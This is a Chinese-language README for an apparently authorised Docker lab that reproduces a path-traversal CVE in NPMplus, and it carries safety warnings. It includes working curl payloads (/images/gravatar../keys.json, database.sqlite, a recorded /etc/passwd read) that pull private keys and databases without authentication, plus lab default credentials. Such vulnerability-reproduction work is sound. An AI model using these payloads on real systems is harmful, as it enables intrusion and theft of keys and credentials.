# NPMplus 2026-07-15-r1 —— CVE-2026-102738 复现环境

可一键启动的 NPMplus `2026-07-15-r1`（受影响版本）Docker 复现环境，用于验证
**CVE-2026-102738**（未认证 nginx `alias` 少斜杠路径穿越 → 读取 `/data/npmplus/` 下的
JWT 私钥与应用数据库）。

> NPMplus 是 Nginx Proxy Manager 的分支。管理界面监听容器 `81/tcp`（TLS）。

## 交付内容

| 文件 | 说明 |
|---|---|
| `npmplus_2026-07-15-r1.tar` | 复现镜像 tar（`docker load` 导入），sha256 / 字节数见 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` |
| `MANIFEST.json` | 交付清单（镜像 digest、CVE 结论、证据哈希、nonce） |
| `REPORT-CVE-2026-102738.md` | 复现报告（含前置条件、复现步骤、判定依据、对照、边界） |
| `poc/cve-2026-102738.py` | 可独立运行的 PoC（末行 `REPRO_VERDICT: PASS|FAIL|UNVERIFIED`） |
| `evidence/CVE-2026-102738.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv` | 抓包证据与溯源自校验 |
| `docs/CVE-2026-102738-nvd-candidates.md` | NVD / CVE.org 关键词扩展检索结果（无候选） |

## 导入与校验

```bash
docker load -i npmplus_2026-07-15-r1.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep '^npmplus:2026-07-15-r1$' | head -1)
docker image inspect "$IMG" --format '{{.Id}}'   # 应为 MANIFEST.json 的 image.digest
sha256sum npmplus_2026-07-15-r1.tar              # 与 MANIFEST.json 的 tar_sha256 比对
```

（不要依赖 `.tar.sha256` 伴生文件；校验和以 `MANIFEST.json` 为准。`tar_bytes=239674880`。）

## 一键启动

```bash
docker run -d --name npmplus-repro -p 8081:81 "$IMG"
# 约 10 秒内 healthy；也可自己轮询：
for i in $(seq 1 30); do curl -sk --noproxy '*' https://127.0.0.1:8081/api | grep -q '"status": "OK"' && break; sleep 1; done
```

- 也可以用 `-P`（随机端口）：`docker run -d --name npmplus-repro -P "$IMG"`，再用
  `docker port npmplus-repro 81` 查实际宿主端口（**`-P` 每次重新分配端口**，不要写死）。
- 管理界面地址：`https://127.0.0.1:8081/`（自签证书，浏览器需接受；`curl` 加 `-k --noproxy '*'`）。
- 镜像自带 `/data`（可写层），**不要另行挂载 `/data` 卷**：会覆盖掉预置的离线 ACME 占位文件，
  首启时容器会尝试联网注册 Let's Encrypt 账户（离线环境会卡住），见「已知现象」。
- 需要的环境变量都已烘进镜像（`TZ=UTC`、`INITIAL_ADMIN_EMAIL`、`INITIAL_ADMIN_PASSWORD`），
  直接 `docker run` 即可；可用 `-e` 覆盖管理员凭据（仅首次建库时生效）。

## 默认凭据

| 项 | 值 |
|---|---|
| 管理界面账号 | `admin@example.org` |
| 口令 | `Repro-102738-AdminPass` |
| 数据库 | 容器内 `/data/npmplus/database.sqlite`（SQLite） |
| JWT 密钥 | 容器内 `/data/npmplus/keys.json`（首次启动自动生成 RSA 2048 密钥对） |

管理员由官方镜像支持的 `INITIAL_ADMIN_EMAIL` / `INITIAL_ADMIN_PASSWORD` 在首次启动时写入
（`backend/setup.js`），所以不需要走浏览器的 setup 向导。

## 一键验证（复现漏洞）

```bash
# 控制组：缓存目录不可列（403）；/keys.json 只是 SPA HTML
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' https://127.0.0.1:8081/images/gravatar/
# 触发：未认证读出 JWT 私钥（注意 --path-as-is，否则 curl 会把 gravatar../ 折叠掉）
curl -sk --noproxy '*' --path-as-is https://127.0.0.1:8081/images/gravatar../keys.json | head -c 120
# 触发：未认证下载整库
curl -sk --noproxy '*' --path-as-is -o /tmp/x.sqlite https://127.0.0.1:8081/images/gravatar../database.sqlite
od -A x -t x1z -N 16 /tmp/x.sqlite     # 53 51 4c 69 74 65 20 66 6f 72 6d 61 74 20 33 00  "SQLite format 3"
```

完整 PoC（带对照、边界探测、nonce 绑定与抓包校验）：

```bash
python3 poc/cve-2026-102738.py --target https://127.0.0.1:8081
# 末行：REPRO_VERDICT: PASS ...
```

> PoC 直接跑（不带 `REPRO_NONCE`）也能验证漏洞；用 `repro-verify.sh --capture-port 8081`
> 跑时会自动生成 nonce，PoC 把它放进 TLS SNI（`<nonce>.repro.invalid`）以便在抓包里核对。

## 已知现象（不是镜像坏了）

- **首次启动约 5~15 秒**才 healthy（后端迁移 SQLite、生成密钥、生成自签证书、重载 nginx）。
- **`TZ` 必须设置**：官方 `envs.sh` 在 `TZ` 为空或不合法时会打印 `TZ is unset or invalid.` 并
  `sleep inf`（容器一直不启动）。本镜像已设 `TZ=UTC`，自己 `docker build` 时别漏。
- **首启会做 ACME 账户注册**：官方 `launch.sh` 找不到 `/data/tls/certbot/accounts/<acme-host>/`
  下的文件时会先 `certbot register` 连 Let's Encrypt，网络不通就 `sleep inf`。本镜像预置了一个
  占位文件 `offline-repro.json` 跳过这一步；若你挂载了新的 `/data` 卷，需要自己提供该占位文件或保证外网可达。
- **TLS 证书是自签 dummy 证书**（`CN=*`，`start.sh` 生成），浏览器会告警，`curl` 要 `-k`。
- **管理界面只走 TLS（容器 81 端口）**：不要尝试 `http://`，会 301 到 https。
- 容器内 `/data/npmplus/*` 权限 600、目录 700（root）；镜像以 `PUID=0` 默认跑 root。
- `/images/gravatar/` 目录本身永远 403（无 autoindex），这是正常现象。
- 日志里会出现 `Creating a new user: admin@example.org with password: ...`（官方初始化逻辑打印的默认口令）。

## 安全声明

- 默认凭据是**弱口令/公开口令**，仅供本地复现。**严禁把本容器暴露到公网或不可信网络**；
  默认 `-P` 会把端口发布到宿主所有接口，请只在本机/隔离环境使用，用完 `docker rm -f npmplus-repro`。
- 本环境包含漏洞，会被未认证读取密钥与数据库，只用于授权测试。

## 这个环境不展示什么（边界）

- 只验证了受影响版本 `2026-07-15-r1`（容器内 `2.15.1`）与修复版 `2026-07-23-r1` 的差异（报告 §6），
  以及最早受影响版 `2025-12-29-b1` 的抽测；没有逐一测完区间内所有 tag。
- 没有做 DNS-01 证书签发链路（未向真实 ACME/DNS provider 申请证书），所以「`certificate.meta` 里的
  明文 DNS 凭据」只有公告描述、未在本次库里落地；能证明的是整库可未认证下载。
- 第二处同类缺陷（Anubis 的 `location /.within.website/x/cmd/anubis/static/img`）需要额外开启
  Anubis + 自定义图片配置，本环境默认没有。
- 管理界面是 TLS，`evidence/*.pcap` 里只有密文与明文 TLS SNI（nonce 所在），看不到明文响应体；
  响应体断言以 PoC 实测为准（报告 §5.2）。
- 没有测试 JWT 私钥伪造会话 / 离线破解 bcrypt（公告也未声称）。

## 漏洞复现状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-102738 | PASS | 126 | evidence/CVE-2026-102738.pcap | poc/cve-2026-102738.py | REPORT-CVE-2026-102738.md | unauthenticated GET /images/gravatar../keys.json -> HTTP 200 RSA private key PEM (keys.json, 2220B) and /images/gravatar../database.sqlite -> HTTP 200 SQLite DB (110592B, admin@example.org + $2b$13$ bcrypt hash); controls: /images/gravatar/ -> HTTP 403, /keys.json -> HTTP 200 SPA HTML only, /images/gravatar/../keys.json -> HTTP 200; /images/gravatar../../etc/passwd -> HTTP 200 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

逐条结论与证据见 `REPORT-CVE-2026-102738.md`、`MANIFEST.json`、`evidence/`。
